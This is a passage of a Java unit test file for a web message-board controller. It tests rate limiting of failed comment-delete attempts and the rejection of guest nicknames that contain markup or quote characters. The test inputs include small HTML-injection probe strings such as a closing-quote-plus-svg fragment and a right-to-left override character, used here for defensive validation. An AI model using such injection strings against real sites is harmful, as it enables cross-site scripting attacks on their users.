                boardController.deleteComment("FunBoard", 9, "secret", null, new MockHttpServletRequest());

        assertEquals(HttpStatus.TOO_MANY_REQUESTS, locked.getStatusCode());
        verify(offenderTracker, org.mockito.Mockito.times(5)).strike(any(), anyBoolean(), isNull(), isNull(),
                anyString());
        verify(boardService, never()).deleteComment("funboard", 9, null, "secret");
    }

    @Test
    void deleteComment_doesNotCountRequestsWithoutPassword() throws Exception {
        doThrow(new java.nio.file.AccessDeniedException("denied"))
                .when(boardService).deleteComment("funboard", 9, null, null);

        boardController.deleteComment("FunBoard", 9, null, null, new MockHttpServletRequest());

        verify(offenderTracker, never()).strike(any(), anyBoolean(), any(), any(), anyString());
    }

    @Test
    void submitPost_rejectsGuestWriterWithMarkupOrQuoteCharacters() throws Exception {
        for (String writer : new String[]{"<b>x</b>", "a\"b", "a'b", "a&b", "a`b", "a\u0000b", "a\u202Eb",
                repeat("닉", 51)}) {
            BoardDTO post = new BoardDTO();
            post.setWriter(writer);
            post.setGuestPassword("1234");
            post.setTitle("제목");
            post.setContent("내용");
            Model model = new ExtendedModelMap();

            assertEquals("alert", boardController.submitPost("funBoard", post, new MockHttpServletRequest(), model),
                    writer);
            assertTrue(String.valueOf(model.asMap().get("msg")).contains("닉네임"), writer);
        }
        verify(boardService, never()).submitPost(anyString(), any(BoardDTO.class));
    }

    @Test
    void addComment_rejectsGuestNicknameWithMarkupOrQuoteCharacters() throws Exception {
        for (String nickname : new String[]{"\"><svg>", "it's", "a&b", "a`b", "a\tb"}) {
            CommentDTO comment = guestComment("댓글", nickname, "secret");

            ResponseEntity<Map<String, String>> response =
                    boardController.addComment("FunBoard", comment, null, new MockHttpServletRequest());

            assertEquals(HttpStatus.BAD_REQUEST, response.getStatusCode(), nickname);
        }
        verify(boardService, never()).addComment(anyString(), any(CommentDTO.class));
    }

    private CommentDTO guestComment(String content, String nickname, String password) {
        CommentDTO comment = new CommentDTO();
        comment.setPostNum(7);
        comment.setContent(content);
        comment.setNickname(nickname);
        comment.setPassword(password);
        return comment;
    }

    private String repeat(String value, int count) {
        StringBuilder result = new StringBuilder(value.length() * count);
        for (int i = 0; i < count; i++) {
            result.append(value);
        }
        return result.toString();
    }
}
